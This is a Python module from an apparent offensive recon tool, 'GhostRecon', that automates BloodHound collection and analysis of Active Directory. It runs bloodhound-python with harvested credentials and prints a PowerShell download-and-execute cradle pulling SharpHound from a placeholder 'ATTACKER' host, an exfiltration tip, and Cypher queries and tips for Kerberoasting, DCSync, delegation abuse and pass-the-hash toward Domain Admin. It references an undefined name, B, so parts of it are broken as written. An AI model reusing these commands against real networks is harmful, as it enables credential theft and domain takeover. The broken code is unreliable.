# -*- coding: utf-8 -*-
"""
bloodhound.py — GhostRecon
BloodHound/neo4j: raccolta dati AD, analisi path, query Cypher.
"""

import re
from pathlib import Path
from modules.output.ui import (
    section, info, ok, warn, err, found, tip, print_module_banner,
    print_menu, ask_choice, ask_string, ask_yes_no, pause,
    C, Y, G, R, M, W, BOLD, RST, DIM
)
from modules.output.utils import run, run_live, save_output, tool_ok, now_ts


def menu_bloodhound(session, jobs=None):
    target_ip = session.active_ip
    out_dir   = session.out_dir
    db        = session.db
    domain    = session.domain or ""

    print_module_banner(
        "BLOODHOUND / AD GRAPH ANALYSIS",
        f"GhostRecon · target: {target_ip}",
        color=R
    )

    if not domain:
        domain = ask_string("Dominio AD (es. corp.local)")
        session.domain = domain

    opts = [
        ("bloodhound-python (remote)", "Raccogli dati AD da remoto (nessun upload)",     "new"),
        ("SharpHound hints",           "Tips per esecuzione SharpHound su target",        "new"),
        ("Avvia neo4j + BloodHound",   "Start server locale neo4j e apri BloodHound",     ""),
        ("Query Cypher — pre-built",   "Query Cypher utili per analisi AD",               "new"),
        ("Shortest path hints",        "Tips percorsi più brevi verso DA",                "new"),
    ]

    while True:
        print_menu("BLOODHOUND", opts, back=True)
        choice = ask_choice("Selezione", len(opts))
        if choice == 0:
            break
        elif choice == 1:
            _bloodhound_python(target_ip, domain, session, out_dir, db, jobs)
        elif choice == 2:
            _sharphound_hints(target_ip, domain)
        elif choice == 3:
            _start_neo4j()
        elif choice == 4:
            _cypher_queries(domain)
        elif choice == 5:
            _shortest_path_tips(domain)
        pause()


def _bloodhound_python(target_ip, domain, session, out_dir, db, jobs):
    section("bloodhound-python — Remote Data Collection")
    if not tool_ok("bloodhound-python") and not tool_ok("bloodhound"):
        warn("bloodhound-python non trovato.")
        tip("Installa: pip install bloodhound")
        return

    tool = "bloodhound-python" if tool_ok("bloodhound-python") else "bloodhound"

    if session.usernames and session.passwords:
        u, p = session.usernames[0], session.passwords[0]
    else:
        u = ask_string("Username AD")
        p = ask_string("Password")

    dc_ip  = ask_string("DC IP", default=target_ip)
    collect = ask_string("Collection method (All/DCOnly/Session/LoggedOn)", default="All")
    bh_dir  = out_dir / "bloodhound_data"
    bh_dir.mkdir(exist_ok=True)

    cmd = (f"{tool} -d {domain} -u '{u}' -p '{p}' "
           f"-dc {dc_ip} -c {collect} --zip -o {bh_dir} 2>&1")
    info(f"Comando: {Y}{cmd}{RST}")

    if jobs and ask_yes_no("Eseguire in background?", default=True):
        jobs.submit("bloodhound_python", cmd, bh_dir / "output.txt", timeout=600)
        return

    output, _ = run_live(cmd, timeout=600)
    zip_files = list(bh_dir.glob("*.zip"))
    if zip_files:
        found(f"BloodHound ZIP generato: {zip_files[0].name}")
        tip(f"Importa {zip_files[0]} in BloodHound GUI")
        if db:
            db.add_loot("bloodhound_zip", zip_files[0].name,
                        file_path=str(zip_files[0]), host_ip=target_ip)


def _sharphound_hints(target_ip, domain):
    section("SharpHound — Collection Hints")
    print(f"\n  {B}Metodi di esecuzione SharpHound:{RST}\n")
    methods = [
        ("PowerShell IEX (memory)",
         f"IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/SharpHound.ps1'); Invoke-BloodHound -CollectionMethod All -Domain {domain} -ZipFileName bh_data.zip"),
        ("Binary diretto",
         f"SharpHound.exe -c All --domain {domain} --zipfilename bh_data.zip"),
        ("Runas altro utente",
         f"runas /netonly /user:{domain}\\user 'SharpHound.exe -c All'"),
        ("DCOnly (stealth)",
         f"SharpHound.exe -c DCOnly --domain {domain}"),
        ("Session loop",
         "SharpHound.exe -c Session --Loop --LoopDuration 02:00:00"),
    ]
    for name, cmd in methods:
        print(f"  {Y}▶{RST} {W}{name}{RST}")
        print(f"    {DIM}{cmd}{RST}\n")
    tip("Esfiltrazione: compress + base64 o SMB share temporaneo")


def _start_neo4j():
    section("neo4j + BloodHound")
    if not tool_ok("neo4j"):
        warn("neo4j non installato.")
        tip("Installa: apt install neo4j")
        return
    info("Avvio neo4j...")
    run("neo4j start", timeout=15)
    ok("neo4j avviato su http://localhost:7474")
    tip("Default creds: neo4j:neo4j (da cambiare al primo login)")
    tip("BloodHound GUI: https://github.com/BloodHoundAD/BloodHound/releases")
    if tool_ok("bloodhound"):
        if ask_yes_no("Aprire BloodHound GUI?", default=True):
            import subprocess
            subprocess.Popen("bloodhound &", shell=True)


def _cypher_queries(domain):
    section("Cypher Queries — Pre-built")
    queries = [
        ("Shortest path to Domain Admins",
         "MATCH p=shortestPath((u:User)-[*1..]->(g:Group {name:'DOMAIN ADMINS@" + domain.upper() + "'})) RETURN p"),
        ("Utenti con DCSync rights",
         "MATCH p=()-[:GetChanges|GetChangesAll]->(d:Domain) RETURN p"),
        ("AS-REP Roastable users",
         "MATCH (u:User {dontreqpreauth:true}) RETURN u.name"),
        ("Kerberoastable users",
         "MATCH (u:User {hasspn:true}) RETURN u.name, u.serviceprincipalnames"),
        ("Computers dove DA ha sessione",
         "MATCH (n:User)-[:HasSession]->(c:Computer) WHERE n.name =~ '(?i).*admin.*' RETURN c.name"),
        ("Utenti con local admin su host",
         "MATCH p=(u:User)-[:AdminTo]->(c:Computer) RETURN u.name, c.name"),
        ("Percorso da utente a DA",
         "MATCH p=shortestPath((u:User {name:'USER@DOMAIN'})-[*1..10]->(g:Group {name:'DOMAIN ADMINS@DOMAIN'})) RETURN p"),
        ("ACL su oggetti AD",
         "MATCH (u:User)-[:WriteDacl|WriteOwner|GenericAll|GenericWrite]->(o) RETURN u.name, type(o), o.name"),
        ("Unconstrained delegation",
         "MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name"),
        ("Constrained delegation",
         "MATCH (u)-[:AllowedToDelegate]->(c) RETURN u.name, c.name"),
    ]
    print(f"\n  {B}Cypher Queries per BloodHound/neo4j:{RST}\n")
    for name, q in queries:
        print(f"  {Y}▶{RST} {W}{name}{RST}")
        print(f"    {DIM}{q}{RST}\n")


def _shortest_path_tips(domain):
    section("Shortest Path Analysis Tips")
    tips = [
        "In BloodHound GUI: Pathfinding → da 'owned user' a 'Domain Admins'",
        "Usa 'Mark as Owned' su ogni account compromesso per aggiornare i path",
        "Controlla sempre: DCSync, WriteDACL, GenericAll, ForceChangePassword",
        "Unconstrained Delegation + Printer Bug = DCSync immediato",
        "Resource-Based Constrained Delegation: WriteProperty su msDS-AllowedToActOnBehalfOfOtherIdentity",
        "Pass-the-Hash funziona anche via WMI/WinRM se RDP è bloccato",
    ]
    print(f"\n  {B}Tips analisi percorsi BloodHound:{RST}\n")
    for t in tips:
        ok(f"  {t}")


# Import mancante
from modules.output.ui import R
